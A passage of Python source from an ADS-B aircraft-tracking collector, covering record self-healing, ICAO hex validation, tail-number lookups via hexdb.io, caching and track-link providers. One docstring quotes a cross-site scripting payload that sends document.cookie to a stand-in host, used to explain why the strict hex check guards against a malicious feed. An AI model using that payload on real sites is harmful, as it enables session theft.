             if speed == value and hour_bucket <= at < hour_bucket + 3600]
    return not found or any(_reading_agrees(readings, i, window) for i in found)


def _highest_stands(conn, icao, known, value, set_at, window) -> bool:
    return altitude_is_plausible(known, value)


def _fastest_in_hour(conn, icao, known, value, last_speed, hour_bucket, window):
    """(value, when) this hourly row can give the fastest record, or None."""
    readings = _speed_readings(conn, icao, hour_bucket, window)
    if any(hour_bucket <= at < hour_bucket + 3600 for at, _ in readings):
        return _best_agreed(readings, hour_bucket, known, window)
    # Past retention the hour's last reading is the only other speed left: the
    # peak has to be close to it. Being that reading is no evidence at all, since
    # a spike often is the last thing heard from an aircraft. Measured on a real
    # install this refused every spike at 650 kt and above, along with some real
    # readings, which only makes the record a little lower.
    if (isinstance(last_speed, (int, float)) and last_speed != value
            and abs(last_speed - value) <= SPEED_AGREE_KT
            and _speed_is_plausible(known, value)):
        return value, hour_bucket
    return None


def _highest_in_hour(conn, icao, known, value, last_speed, hour_bucket, window):
    return (value, hour_bucket) if altitude_is_plausible(known, value) else None


# record_type -> the sightings_hourly column it comes from, whether a stored
# value stands, and what an hourly row can give it.
_CHECKED_RECORDS = {
    "fastest_ever": ("max_speed", _fastest_stands, _fastest_in_hour),
    "highest_altitude_ever": ("max_altitude", _highest_stands, _highest_in_hour),
}


def heal_all_time_records(conn, window: int = SPEED_AGREE_SEC) -> None:
    """Replace a fastest or highest record that fails today's checks, or that is
    missing, with the best reading that passes. Runs on every start, so tightening
    a check corrects old records.

    Walks sightings_hourly, which is never pruned, so there is an answer however
    short retention is. set_at is when it happened, never now, so the daily summary
    doesn't report an old reading as new, and nothing is notified. A healthy record
    costs a few lookups; only a rebuild sorts the table."""
    for record_type, (column, stands, in_hour) in _CHECKED_RECORDS.items():
        stored = conn.execute(
            "SELECT value, icao, aircraft_type, set_at FROM stats_records WHERE record_type = ?",
            (record_type,)).fetchone()
        if stored and stands(conn, stored[1], _known_type(conn, stored[1], stored[2]),
                             float(stored[0]), stored[3], window):
            continue
        best = None
        candidates = conn.execute(f"""
            SELECT icao, callsign, aircraft_type, {column}, last_speed, hour_bucket
            FROM sightings_hourly
            WHERE typeof({column}) IN ('integer', 'real') AND icao NOT LIKE '~%'
            ORDER BY {column} DESC
        """)
        for icao, callsign, aircraft_type, value, last_speed, hour_bucket in candidates:
            if best and value <= best[0]:
                break
            known = _known_type(conn, icao, aircraft_type)
            found = in_hour(conn, icao, known, value, last_speed, hour_bucket, window)
            if found and (not best or found[0] > best[0]):
                best = (found[0], icao, callsign or "", known, found[1])
        candidates.close()
        if stored:
            conn.execute("DELETE FROM stats_records WHERE record_type = ?", (record_type,))
            logger.info("Self-healing %s: stored %s for type %s fails the current checks",
                        record_type, stored[0], stored[2] or "(unknown)")
        if best:
            conn.execute(
                """INSERT INTO stats_records
                   (record_type, value, icao, callsign, aircraft_type, set_at, extra)
                   VALUES (?, ?, ?, ?, ?, ?, '')""", (record_type, *best))
            logger.info("New %s after self-heal: %s (%s · %s)", record_type, best[0],
                        best[2] or "(no callsign)", best[3] or "(unknown type)")
        elif stored:
            logger.info("Self-heal found no valid reading for %s: record cleared; "
                        "the next qualifying sighting sets it", record_type)


def is_pseudo_icao(icao: Optional[str]) -> bool:
    """True for TIS-B/MLAT pseudo-targets. dump1090 prefixes these with
    '~' to indicate the ICAO is synthetic (not broadcast directly by the
    aircraft). Their data is ATC-relayed and often inaccurate or
    incomplete — excluded from all stats extremes."""
    return bool(icao) and str(icao).startswith("~")


# A real Mode S address is exactly 6 hex digits; dump1090 prefixes synthetic
# TIS-B/MLAT targets with a single '~' (see is_pseudo_icao). Nothing else is a
# valid aircraft address.
_ICAO_HEX_RE = re.compile(r"^~?[0-9A-F]{6}$")


def clean_icao_hex(raw) -> str:
    """Normalize an ADS-B ICAO hex to canonical upper-case form, or return ''
    if it isn't a valid address.

    v3.4.84: this is a SECURITY boundary, not just tidiness. The hex flows from
    the (config-controlled, untrusted) feed all the way into the UI, where it is
    interpolated into onclick JS-string and element-id contexts. A malicious or
    MITM'd feed could otherwise send a 'hex' like
    `');fetch('//evil/?c='+document.cookie);//` and have it stored and later
    executed in the operator's browser. By accepting only `~?[0-9A-F]{6}` at
    every ingest point, no quote/script/markup character can ever reach those
    sinks. Callers treat '' as "drop this contact"."""
    if not raw or not isinstance(raw, str):
        return ""
    v = raw.strip().upper()
    return v if _ICAO_HEX_RE.match(v) else ""


# Watchlist tail numbers → ICAO hex, shared by the collector and the server
# (same process, see main.py). KEY → {"icaos": [...], "status": found | pending |
# unknown | error, "next_try": epoch seconds}. hexdb says a registration can be
# reused by more than one airframe, so every hex for a tail is watched.
# _tail_map is replaced whole on any change, so readers need no lock.
TAIL_RETRY_UNKNOWN_SEC = 6 * 3600   # hexdb answered: it has no such tail
TAIL_RETRY_ERROR_SEC = 5 * 60       # no usable answer, hexdb is down or struggling
_tail_lock = threading.Lock()
_tail_state: Dict[str, Dict[str, Any]] = {}
_tail_map: Dict[str, List[str]] = {}
_tail_generation = 0
_tail_db_path: Optional[str] = None

# v2.49.0: TTLs for the persistent ICAO→registration cache (hexdb_cache table).
# Positive entries (we got a registration back) are considered fresh for 30
# days — aircraft registrations rarely change, so re-asking hexdb every month
# is a reasonable middle ground between "respect the free API" and "catch
# re-registrations eventually." Negative entries (hexdb 404 or empty response)
# expire sooner because hexdb's dataset grows over time — an aircraft unknown
# today may be known next week.
HEXDB_POSITIVE_TTL_DAYS = 30
HEXDB_NEGATIVE_TTL_DAYS = 7
# Error entries are treated as short-lived misses — retry on the next lookup.
# No TTL because they never enter the cache (see resolve_icao_to_tail — only
# positive and negative outcomes are persisted).
#
# Rolling events log retention. Cleanup runs alongside the other retention
# sweeps in cleanup_old_data.
HEXDB_EVENTS_RETENTION_DAYS = 7

# Cache of ICAO → registration (tail) lookups. Populated on-demand by the
# server's /api/resolve-tail endpoint — not by the collector itself (the
# collector has no reason to reverse-resolve). In-memory only; cache is
# rebuilt on service restart. Most of the cost is amortised because the same
# aircraft appear on the Watchlist/Military tabs across refresh cycles.
# None value means "looked up, none found" so we don't retry dead ICAOs.
_ICAO_CACHE: Dict[str, Optional[str]] = {}

# v3.4.138: ICAO hex → hexdb ICAOTypeCode ('' = hexdb has none), filled
# alongside _ICAO_CACHE by resolve_icao_to_tail and by _warm_type_codes.
# Read with no I/O on the hot path (normalize, /api/live) — see
# type_and_desc. In-memory only, like _ICAO_CACHE.
_TYPE_CODE_CACHE: Dict[str, str] = {}

# Counters for ICAO→tail resolver observability. Reset on process start.
# Exposed via /api/resolve-tail/debug so operators can see at a glance
# whether the resolver is actually working, or whether hexdb.io is
# unreachable from this host. Without these, a silent-fail would look
# exactly like "cache is cold, be patient" — indistinguishable for days.
_icao_resolver_stats = {
    "attempts": 0,         # total hexdb GET attempts
    "successes_positive": 0,  # returned a Registration
    "successes_negative": 0,  # hexdb 404 or empty Registration
    "network_errors": 0,   # exceptions (DNS, timeout, TLS, etc.)
    "last_error": None,    # repr of the most recent exception
    "last_success_icao": None,  # last ICAO that produced a positive result
}


# =============================================================================
# Tail Number → ICAO Hex Lookup
# =============================================================================

_N_NUMBER_RE = re.compile(r"N([1-9][0-9]{0,4})([A-HJ-NP-Z]{0,2})")
_N_NUMBER_LETTERS = "ABCDEFGHJKLMNPQRSTUVWXYZ"   # no I or O


def _n_number_to_icao(tail: str) -> Optional[str]:
    """ICAO hex of a US registration, or None if it isn't a valid N-number.

    The US block is handed out in registration order, N1 = A00001 up to
    N99999 = ADF7C7, so this is arithmetic: no lookup, no outage, and it covers
    aircraft hexdb has never heard of. Under each digit come the letter
    suffixes (601 of them: A, AA, AB .. AZ, B, BA ..) and then one sub-block
    per next digit."""
    match = _N_NUMBER_RE.fullmatch(tail)
    if not match or len(match.group(1)) + len(match.group(2)) > 5:
        return None
    digits, letters = match.groups()
    value = 0xA00001 + (int(digits[0]) - 1) * 101711
    for digit, block in zip(digits[1:4], (10111, 951, 35)):
        value += 601 + int(digit) * block
    if len(digits) == 5:
        value += 25 + int(digits[4])
    elif len(digits) == 4:
        # Only one character is left after four digits, so no two-letter tree.
        if letters:
            value += 1 + _N_NUMBER_LETTERS.index(letters[0])
    elif letters:
        value += 1 + _N_NUMBER_LETTERS.index(letters[0]) * 25
        if len(letters) == 2:
            value += 1 + _N_NUMBER_LETTERS.index(letters[1])
    return f"{value:06X}"


def _tail_key(tail: Any) -> str:
    return str(tail or "").strip().upper()


def _tail_local_icaos(key: str, db_path: Optional[str]) -> List[str]:
    """Hexes for a tail from local sources: N-number arithmetic plus every
    positive hexdb_cache row with that registration (an aircraft that kept an
    older hex through a re-registration shows up here). Never the network, so
    it is safe on the poll thread and in request handlers."""
    icaos: List[str] = []
    n_icao = _n_number_to_icao(key)
    if n_icao:
        icaos.append(n_icao)
    if db_path:
        try:
            conn = _open_db_conn(db_path)
            try:
                rows = conn.execute(
                    "SELECT icao FROM hexdb_cache "
                    "WHERE UPPER(registration) = ? AND last_outcome = 'positive'",
                    (key,),
                ).fetchall()
            finally:
                conn.close()
            for (icao,) in rows:
                icao = (icao or "").upper()
                if icao and icao not in icaos:
                    icaos.append(icao)
        except sqlite3.Error as e:
            # e.g. no hexdb_cache yet on a brand-new database.
            logger.debug(f"hexdb_cache read failed for tail {key}: {e}")
    return icaos


def _publish_tail_map_locked() -> None:
    global _tail_map, _tail_generation
    new_map = {k: list(v["icaos"]) for k, v in _tail_state.items() if v["icaos"]}
    if new_map != _tail_map:
        _tail_map = new_map
        _tail_generation += 1


def sync_watchlist_tails(config: Dict) -> None:
    """Line the tail table up with the watchlist. Local work only: a new tail
    is settled here if it can be, otherwise it waits for the hexdb worker
    (run_due_tail_lookup). Cheap when nothing changed, so it runs every poll."""
    global _tail_db_path
    db_path = (config.get("data") or {}).get("db_file") or _db_path
    _tail_db_path = db_path
    keys = {
        _tail_key(e.get("tail"))
        for e in (config.get("watchlist") or [])
        if isinstance(e, dict) and e.get("tail") and not e.get("icao")
    }
    keys.discard("")
    with _tail_lock:
        new_keys = keys - set(_tail_state)
        gone = set(_tail_state) - keys
        for key in gone:
            del _tail_state[key]
        if gone:
            _publish_tail_map_locked()
    if not new_keys:
        return
    local = {key: _tail_local_icaos(key, db_path) for key in new_keys}
    with _tail_lock:
        for key, icaos in local.items():
            if key in _tail_state:
                continue    # the poll thread and a request handler both got here
            _tail_state[key] = {"icaos": icaos,
                                "status": "found" if icaos else "pending",
                                "next_try": 0.0}
            if icaos:
                logger.info(f"Watchlist: tail {key} → {', '.join(icaos)}")
        _publish_tail_map_locked()
    if not all(local.values()):
        hexdb_resolver.start_worker()


def watchlist_tail_map() -> Dict[str, List[str]]:
    """{TAIL: [ICAO, ...]} for every tail resolved so far."""
    return _tail_map


def watchlist_tail_status(tail: Any) -> str:
    """found, pending (not asked yet), unknown (hexdb has no record) or error
    (hexdb gave no usable answer)."""
    return _tail_state.get(_tail_key(tail), {}).get("status", "pending")


def watchlist_signature(config: Dict) -> tuple:
    """Changes when the watchlist's lookup needs rebuilding: an entry changed,
    or a tail has just been resolved."""
    entries = tuple(sorted(
        (e.get("icao") or "", e.get("tail") or "", e.get("callsign") or "",
         e.get("model") or "", e.get("label") or "")
        for e in (config.get("watchlist") or [])
    ))
    return entries, _tail_generation


def _hexdb_lookup_tail(key: str) -> Tuple[str, List[str], str]:
    """Ask hexdb for a registration: (outcome, icaos, why). Only a 200 with no
    matching result means "unknown". A 404, 429, 5xx, timeout or odd body says
    nothing about the aircraft, so it is an "error" and is retried sooner.

    v1 has no such route (/api/v1/aircraft/registration/... is a 404 page), so
    this is v2 even though the hex lookups in resolve_icao_to_tail stay on v1,
    which hexdb's docs say keeps working."""
    now_ts = int(time.time())
    db_path = _tail_db_path

    def log_event(kind: str) -> None:
        if not db_path:
            return
        try:
            conn = _open_db_conn(db_path)
            try:
                _hexdb_event_log(conn, kind, None, now_ts)
                conn.commit()
            finally:
                conn.close()
        except sqlite3.Error as e:
            logger.debug(f"hexdb event log failed: {e}")

    try:
        resp = requests.get("https://hexdb.io/api/v2/aircraft",
                            params={"registration": key}, timeout=10)
        if resp.status_code != 200:
            raise ValueError(f"HTTP {resp.status_code}")
        results = resp.json()["results"]
        if not isinstance(results, list):
            raise ValueError("results is not a list")
    except Exception as e:
        log_event("miss_error")
        return "error", [], f"{type(e).__name__}: {e}"

    matches: Dict[str, Dict] = {}
    for row in results:
        if (isinstance(row, dict)
                and str(row.get("registration") or "").strip().upper() == key):
            icao = clean_icao_hex(row.get("hex"))
            if icao:
                matches.setdefault(icao, row)
    if not matches:
        log_event("miss_negative")
        return "unknown", [], ""

    # v2 returns what the hex lookup would, so cache it: the server, the detail
    # page and a later restart can all use it without asking hexdb again.
    for icao, row in matches.items():
        tc = str(row.get("icao_type_code") or "").strip().upper()
        type_code = tc if _TYPE_DESIGNATOR_RE.match(tc) else ""
        _ICAO_CACHE[icao] = key
        _TYPE_CODE_CACHE[icao] = type_code
        if db_path:
            try:
                conn = _open_db_conn(db_path)
                try:
                    _hexdb_cache_write(
                        conn, icao, key, "positive", now_ts,
                        registered_owner=str(row.get("registered_owner") or "").strip() or None,
                        manufacturer=str(row.get("manufacturer") or "").strip() or None,
                        type_code=type_code)
                    _hexdb_event_log(conn, "miss_positive", icao, now_ts)
                    conn.commit()
                finally:
                    conn.close()
            except sqlite3.Error as e:
                logger.debug(f"hexdb cache write failed for tail {key}: {e}")
    return "found", list(matches), ""


def _record_tail_outcome(key: str, outcome: str, icaos: List[str], why: str = "") -> None:
    now = time.time()
    with _tail_lock:
        state = _tail_state.get(key)
        if state is None:
            return      # removed from the watchlist while we were asking
        previous = state["status"]
        state["status"] = outcome
        state["icaos"] = icaos
        if outcome == "unknown":
            state["next_try"] = now + TAIL_RETRY_UNKNOWN_SEC
        elif outcome == "error":
            state["next_try"] = now + TAIL_RETRY_ERROR_SEC
            # hexdb is struggling: hold the rest back rather than wait out a
            # timeout for each of them in turn.
            for other in _tail_state.values():
                if not other["icaos"] and other["next_try"] <= now:
                    other["next_try"] = now + TAIL_RETRY_ERROR_SEC
                    if other["status"] == "pending":
                        other["status"] = "error"
        _publish_tail_map_locked()
    if outcome == previous:
        return
    if outcome == "found":
        logger.info(f"Watchlist: tail {key} → {', '.join(icaos)}")
    elif outcome == "unknown":
        logger.warning(f"Watchlist: could not resolve tail '{key}': hexdb.io has "
                       f"no record of it. Checking again every "
                       f"{TAIL_RETRY_UNKNOWN_SEC // 3600} hours.")
    else:
        logger.warning(f"Watchlist: tail lookup failed for '{key}' ({why}). "
                       f"Retrying every {TAIL_RETRY_ERROR_SEC // 60} minutes.")


def run_due_tail_lookup() -> bool:
    """Settle one tail that is due. Runs on the shared hexdb worker, never the
    poll thread, so a slow hexdb can't hold up polling and the combined hexdb
    rate stays at the worker's pace. Returns True if it asked hexdb."""
    now = time.time()
    with _tail_lock:
        key = next((k for k, v in _tail_state.items()
                    if not v["icaos"] and v["next_try"] <= now), None)
    if key is None:
        return False
    # The cache may have learned this registration since the last try.
    icaos = _tail_local_icaos(key, _tail_db_path)
    if icaos:
        _record_tail_outcome(key, "found", icaos)
        return False
    outcome, icaos, why = _hexdb_lookup_tail(key)
    _record_tail_outcome(key, outcome, icaos, why)
    return True


# =============================================================================
# ICAO Hex → Tail Number Lookup (reverse direction)
# =============================================================================

def _hexdb_cache_check(conn, key: str,
                       now_ts: int) -> Tuple[str, Optional[str], Optional[str]]:
    """Look up `key` in hexdb_cache. Returns ("fresh_positive", reg, type_code)
    or ("fresh_negative", None, type_code) if the cached entry is still within
    TTL, otherwise ("stale", None, None) meaning the caller should refresh
    from hexdb.

    Updates hit_count / last_hit_at on fresh hits so we can see per-entry
    reuse activity in diagnostics."""
    row = conn.execute(
        "SELECT registration, resolved_at, last_outcome, registered_owner, type_code "
        "FROM hexdb_cache WHERE icao = ?",
        (key,),
    ).fetchone()
    if not row:
        return ("miss_never_cached", None, None)
    reg, resolved_at, last_outcome, registered_owner, type_code = row
    # Pick the TTL based on what the cache recorded
    ttl_days = (HEXDB_POSITIVE_TTL_DAYS if last_outcome == "positive"
                else HEXDB_NEGATIVE_TTL_DAYS)
    age_days = (now_ts - resolved_at) / 86400.0
    if age_days > ttl_days:
        return ("stale", None, None)
    # v3.4.58: registry-enrichment self-heal. A positive entry written
    # before the registered_owner column existed (or before this feature
    # shipped) has a registration but a NULL owner. Treat it as stale so
    # the next resolve re-fetches once and backfills owner/manufacturer
    # from the same hexdb response — existing installs fill in gradually
    # as their aircraft are looked at, without a bulk re-fetch. Only the
    # positive case qualifies: a negative entry legitimately has no owner.
    # '' is the looked-up-and-none answer (see _hexdb_cache_write).
    if last_outcome == "positive" and registered_owner is None:
        return ("stale", None, None)
    # v3.4.138: same self-heal for the type code. NULL means "written before
    # type_code existed" ('' is the looked-up-and-none answer), for either
    # outcome — hexdb can know a type for an airframe it has no reg for.
    if type_code is None:
        return ("stale", None, None)
    # Fresh hit — bump counters
    conn.execute(
        "UPDATE hexdb_cache SET hit_count = hit_count + 1, last_hit_at = ? WHERE icao = ?",
        (now_ts, key),
    )
    if last_outcome == "positive":
        return ("fresh_positive", reg, type_code)
    return ("fresh_negative", None, type_code)


def _hexdb_cache_write(conn, key: str, reg: Optional[str],
                       outcome: str, now_ts: int,
                       registered_owner: Optional[str] = None,
                       manufacturer: Optional[str] = None,
                       type_code: str = "") -> None:
    """Upsert into hexdb_cache. Resets hit_count to 0 on refresh because the
    entry is effectively new.

    v3.4.58: also persists registered_owner / manufacturer (parsed from the
    same hexdb forward response as the registration) and mirrors them onto
    seen_aircraft so the detail page can read them without a hexdb call.

    v3.4.138: also persists type_code. Stored as '' (never NULL) when hexdb
    has none, so _hexdb_cache_check can tell it from a pre-v15 row. The owner of
    a positive answer works the same way: '' means hexdb knows this aircraft and
    has no owner for it, where NULL means written before owners were stored."""
    conn.execute("""
        INSERT INTO hexdb_cache (icao, registration, resolved_at, last_outcome,
                                 hit_count, last_hit_at, registered_owner, manufacturer,
                                 type_code)
        VALUES (?, ?, ?, ?, 0, NULL, ?, ?, ?)
        ON CONFLICT(icao) DO UPDATE SET
            registration = excluded.registration,
            resolved_at = excluded.resolved_at,
            last_outcome = excluded.last_outcome,
            hit_count = 0,
            last_hit_at = NULL,
            registered_owner = excluded.registered_owner,
            manufacturer = excluded.manufacturer,
            type_code = excluded.type_code
    """, (key, reg, now_ts, outcome,
          (registered_owner or "") if outcome == "positive" else None,
          manufacturer or None, type_code or ""))
    # v2.51.0: when hexdb resolves a registration, mirror it into
    # seen_aircraft so search results carry tail registration without
    # needing a JOIN at query time. Only write if reg is non-empty —
    # outcome="miss" calls pass reg=None / "" and we don't want to
    # overwrite a previously-resolved registration with a miss.
    # Flavor C: registration is an FTS-indexed field, so mark dirty
    # so the cycle-end flush picks it up.
    if reg:
        conn.execute(
            "UPDATE seen_aircraft SET registration = ?, fts_dirty = 1 "
            "WHERE icao = ? AND (registration IS NULL OR registration != ?)",
            (reg, key, reg),
        )
    # v3.4.58: mirror owner/manufacturer onto seen_aircraft. Separate from
    # the registration mirror because hexdb may know an owner even where
    # these were previously NULL, and we only overwrite when we actually
    # have a non-empty value (never clobber a known owner with a blank).
    # Not FTS-indexed, so no fts_dirty bump needed.
    if registered_owner:
        conn.execute(
            "UPDATE seen_aircraft SET registered_owner = ? "
            "WHERE icao = ? AND (registered_owner IS NULL OR registered_owner != ?)",
            (registered_owner, key, registered_owner),
        )
    if manufacturer:
        conn.execute(
            "UPDATE seen_aircraft SET manufacturer = ? "
            "WHERE icao = ? AND (manufacturer IS NULL OR manufacturer != ?)",
            (manufacturer, key, manufacturer),
        )
    # v3.4.138: fill a BLANK seen_aircraft type from hexdb's type code, so
    # aircraft from a typeless feed (and rows migration v16 blanked) get a
    # real type when looked up — detail page, Track links — not only when
    # re-sighted. Never overwrites a type the feed supplied. Category follows
    # the type (military stays military); type is FTS-indexed → fts_dirty.
    if type_code:
        row = conn.execute(
            "SELECT aircraft_type_desc, category FROM seen_aircraft "
            "WHERE icao = ? AND (aircraft_type IS NULL OR aircraft_type = '')",
            (key,),
        ).fetchone()
        if row:
            from categorize import classify
            desc, category = row
            code, desc = faa_types.correct(key, type_code, desc)
            new_cat = (category if category == "military"
                       else classify(code, desc, False))
            conn.execute(
                "UPDATE seen_aircraft SET aircraft_type = ?, aircraft_type_desc = ?, "
                "category = ?, fts_dirty = 1 WHERE icao = ?",
                (code, desc, new_cat, key),
            )


def _hexdb_event_log(conn, kind: str, icao: Optional[str], now_ts: int) -> None:
    """Append one row to hexdb_events. Fire-and-forget — wrapped in try/except
    at the call site because an events-log failure should never break a lookup."""
    conn.execute(
        "INSERT INTO hexdb_events (ts, kind, icao) VALUES (?, ?, ?)",
        (now_ts, kind, icao),
    )


def hexdb_cache_stats() -> Dict[str, Any]:
    """Return stats about the persistent hexdb cache, for the Status page.

    v2.49.0: computed fresh on each call from hexdb_cache + hexdb_events.
    Cheap enough to run inside /api/status (both tables are small —
    cache is bounded by the size of your local sky traffic over 30 days,
    events log is bounded by HEXDB_EVENTS_RETENTION_DAYS). If these
    queries ever show up in /api/perf/diagnostics as slow, consider
    caching the result with a short TTL.

    Shape:
      {
        "cache_size": int,           # total entries currently stored
        "refreshed_24h": int,        # entries written/refreshed in last 24h
        "events_24h": {
            "hit": int,              # served from cache
            "miss_positive": int,    # cache miss, hexdb returned a reg
            "miss_negative": int,    # cache miss, hexdb said no
            "miss_error": int,       # cache miss, network/hexdb failed
            "total": int,            # sum of the above
        },
        "hit_rate_pct": int | None,  # hits / total * 100, or None if no events
        "db_available": bool,        # False if set_db_path hasn't been called
      }
    """
    if not _db_path:
        return {
            "cache_size": 0, "refreshed_24h": 0,
            "events_24h": {"hit": 0, "miss_positive": 0, "miss_negative": 0,
                           "miss_error": 0, "total": 0},
            "hit_rate_pct": None, "db_available": False,
        }
    try:
        now_ts = int(time.time())
        day_ago = now_ts - 86400
        conn = _open_db_conn(_db_path)
        # Cache size
        size = conn.execute("SELECT COUNT(*) FROM hexdb_cache").fetchone()[0]
        refreshed = conn.execute(
            "SELECT COUNT(*) FROM hexdb_cache WHERE resolved_at >= ?",
            (day_ago,),
        ).fetchone()[0]
        # Events breakdown
        rows = conn.execute("""
            SELECT kind, COUNT(*) FROM hexdb_events
            WHERE ts >= ?
            GROUP BY kind
        """, (day_ago,)).fetchall()
        conn.close()
        events = {"hit": 0, "miss_positive": 0, "miss_negative": 0, "miss_error": 0}
        for kind, count in rows:
            if kind in events:
                events[kind] = count
        events["total"] = sum(events[k] for k in
                              ("hit", "miss_positive", "miss_negative", "miss_error"))
        hit_rate = (int(events["hit"] * 100 / events["total"])
                    if events["total"] > 0 else None)
        return {
            "cache_size": size,
            "refreshed_24h": refreshed,
            "events_24h": events,
            "hit_rate_pct": hit_rate,
            "db_available": True,
        }
    except Exception as e:
        logger.debug(f"hexdb_cache_stats failed: {e}")
        return {
            "cache_size": 0, "refreshed_24h": 0,
            "events_24h": {"hit": 0, "miss_positive": 0, "miss_negative": 0,
                           "miss_error": 0, "total": 0},
            "hit_rate_pct": None, "db_available": False,
        }


def resolve_icao_to_tail(icao: str) -> Optional[str]:
    """Look up aircraft registration (tail number) from an ICAO hex code via
    hexdb.io. Used by the server's /api/resolve-tail endpoint to populate
    Track-link URLs for providers (FR24, AirNav, PlaneFinder) that want a
    registration rather than a hex.

    v2.49.0: now backed by a persistent cache in the hexdb_cache SQLite
    table (survives restarts). Per-entry TTLs — positive entries are
    considered fresh for HEXDB_POSITIVE_TTL_DAYS, negative for
    HEXDB_NEGATIVE_TTL_DAYS. Every lookup logs one row to hexdb_events
    (kind = hit / miss_positive / miss_negative / miss_error) so the
    Status page can show accurate 24h counts. In-memory _ICAO_CACHE still
    exists as a warm front cache — hit first, then DB, then hexdb.

    Returns None on: unknown-to-hexdb ICAOs, hexdb returning no Registration
    field, network errors. Callers should treat None as 'no reg; fall back
    to hex-based URL'.

    Observability: maintains _icao_resolver_stats for operator inspection
    via /api/resolve-tail/debug. First success and first network error are
    logged at INFO/ERROR level respectively so operators can spot a broken
    resolver without having to dig through log levels."""
    key = (icao or "").upper().strip()
    if not key:
        return None

    # In-memory front cache — same-process calls avoid even the SQLite hit.
    # Populated from DB on first lookup this process-life.
    if key in _ICAO_CACHE:
        # Log as a hit in the events table too, if we have a db_path,
        # so the 24h stats reflect real usage (not just cold misses).
        if _db_path:
            try:
                conn = _open_db_conn(_db_path)
                _hexdb_event_log(conn, "hit", key, int(time.time()))
                # Bump hit_count on the persistent entry too
                conn.execute(
                    "UPDATE hexdb_cache SET hit_count = hit_count + 1, last_hit_at = ? WHERE icao = ?",
                    (int(time.time()), key),
                )
                conn.commit()
                conn.close()
            except Exception as e:
                logger.debug(f"hexdb event log failed (memory hit): {e}")
        return _ICAO_CACHE[key]

    now_ts = int(time.time())

    # DB cache check (second layer). Only attempted when set_db_path has been
    # called — if not, fall through to live hexdb fetch like pre-v2.49.0.
    if _db_path:
        try:
            conn = _open_db_conn(_db_path)
            outcome, cached_reg, cached_type = _hexdb_cache_check(conn, key, now_ts)
            if outcome in ("fresh_positive", "fresh_negative"):
                _ICAO_CACHE[key] = cached_reg  # warm the in-memory layer
                _TYPE_CODE_CACHE[key] = cached_type or ""
                _hexdb_event_log(conn, "hit", key, now_ts)
                conn.commit()
                conn.close()
                return cached_reg
            conn.close()
            # outcome is "stale" or "miss_never_cached" — fall through to hexdb
        except Exception as e:
            logger.debug(f"hexdb cache read failed for {key}: {e}")
            # Fall through and try live

    # Cache miss (or no DB wired up yet) — go to hexdb
    _icao_resolver_stats["attempts"] += 1
    type_code = ""
    try:
        # hexdb.io's aircraft endpoint is /api/v1/aircraft/{hex} — note the
        # hex goes directly after /aircraft/. Earlier versions used an
        # extraneous /icao/ segment, which 404'd for every lookup and caused
        # every Track ↗ link to fall back. Fixed in v2.36.5.
        url = f"https://hexdb.io/api/v1/aircraft/{key}"
        resp = requests.get(url, timeout=10)
        if resp.status_code == 200:
            data = resp.json()
            reg = (data.get("Registration") or "").strip().upper()
            # v3.4.58: the same forward response carries the registered
            # owner and manufacturer — capture them so the detail page can
            # show "owned by …" without a second lookup or an external site.
            owner = (data.get("RegisteredOwners") or "").strip()
            manuf = (data.get("Manufacturer") or "").strip()
            # v3.4.138: and the ICAO type designator, for feeds without `t`
            # (see feed_type_code). Validated like a feed value.
            tc = str(data.get("ICAOTypeCode") or "").strip().upper()
            type_code = tc if _TYPE_DESIGNATOR_RE.match(tc) else ""
            _TYPE_CODE_CACHE[key] = type_code
            if reg:
                _ICAO_CACHE[key] = reg
                if _db_path:
                    try:
                        conn = _open_db_conn(_db_path)
                        _hexdb_cache_write(conn, key, reg, "positive", now_ts,
                                           registered_owner=owner or None,
                                           manufacturer=manuf or None,
                                           type_code=type_code)
                        _hexdb_event_log(conn, "miss_positive", key, now_ts)
                        conn.commit()
                        conn.close()
                    except Exception as e:
                        logger.debug(f"hexdb cache write failed: {e}")
                # First-of-process-life success: log at INFO so operators
                # can confirm the resolver is actually working.
                if _icao_resolver_stats["successes_positive"] == 0:
                    logger.info(
                        f"ICAO→tail resolver working: {key} → {reg} "
                        f"(first successful lookup this process life)"
                    )
                else:
                    logger.debug(f"Resolved ICAO {key} → tail {reg}")
                _icao_resolver_stats["successes_positive"] += 1
                _icao_resolver_stats["last_success_icao"] = key
                return reg
        # 404 or empty Registration field → negative-cache so we don't retry
        _ICAO_CACHE[key] = None
        _TYPE_CODE_CACHE[key] = type_code
        if _db_path:
            try:
                conn = _open_db_conn(_db_path)
                _hexdb_cache_write(conn, key, None, "negative", now_ts,
                                   type_code=type_code)
                _hexdb_event_log(conn, "miss_negative", key, now_ts)
                conn.commit()
                conn.close()
            except Exception as e:
                logger.debug(f"hexdb cache write failed: {e}")
        _icao_resolver_stats["successes_negative"] += 1
        return None
    except Exception as e:
        _icao_resolver_stats["network_errors"] += 1
        _icao_resolver_stats["last_error"] = repr(e)
        if _db_path:
            try:
                conn = _open_db_conn(_db_path)
                _hexdb_event_log(conn, "miss_error", key, now_ts)
                conn.commit()
                conn.close()
            except Exception:
                pass
        # First network error: log at ERROR so a fundamentally-broken
        # resolver shouts loud enough to notice. Subsequent errors drop to
        # WARNING, then DEBUG, to avoid spamming logs when hexdb is down.
        if _icao_resolver_stats["network_errors"] == 1:
            logger.error(
                f"ICAO→tail resolver: FIRST network error for {key}: {e}. "
                f"If this persists, check that hexdb.io is reachable from "
                f"this host (curl https://hexdb.io/api/v1/aircraft/{key})."
            )
        elif _icao_resolver_stats["network_errors"] < 10:
            logger.warning(f"ICAO→tail lookup failed for {key}: {e}")
        else:
            logger.debug(f"ICAO→tail lookup failed for {key}: {e}")
        # Transient error — don't cache the outcome (might succeed next time).
        return None


# ---------------------------------------------------------------------------
# Track-link providers — single source of truth for external tracker URLs.
# ---------------------------------------------------------------------------
# Each provider entry has two URL templates with placeholder tokens:
#   {HEX_UPPER} / {HEX_LOWER}  — the aircraft's ICAO hex
#   {REG_UPPER} / {REG_LOWER}  — the aircraft's registration ('tail number')
#
# Each provider declares whether it *needs* the registration (reg_required).
# Registration-needing providers fall back to the fallback provider when the
# reg isn't resolvable.
#
# v2.44.1: this dict is exposed via /api/ui-config as the canonical
# definition; the frontend TRACK_LINK_URLS helper uses these templates
# instead of redeclaring the URL shapes. Before this release we maintained
# the mapping twice (once here in collector.py, once in templates/index.html),
# which was a guaranteed-to-bitrot source of tech debt.
TRACK_LINK_PROVIDERS = {
    "airplanes_live": {
        "label": "airplanes.live",
        "url": "https://globe.airplanes.live/?icao={HEX_LOWER}",
        "reg_required": False,
    },
    "flightaware": {
        "label": "FlightAware",
        "url": "https://flightaware.com/live/modes/{HEX_UPPER}/redirect",
        "reg_required": False,
    },
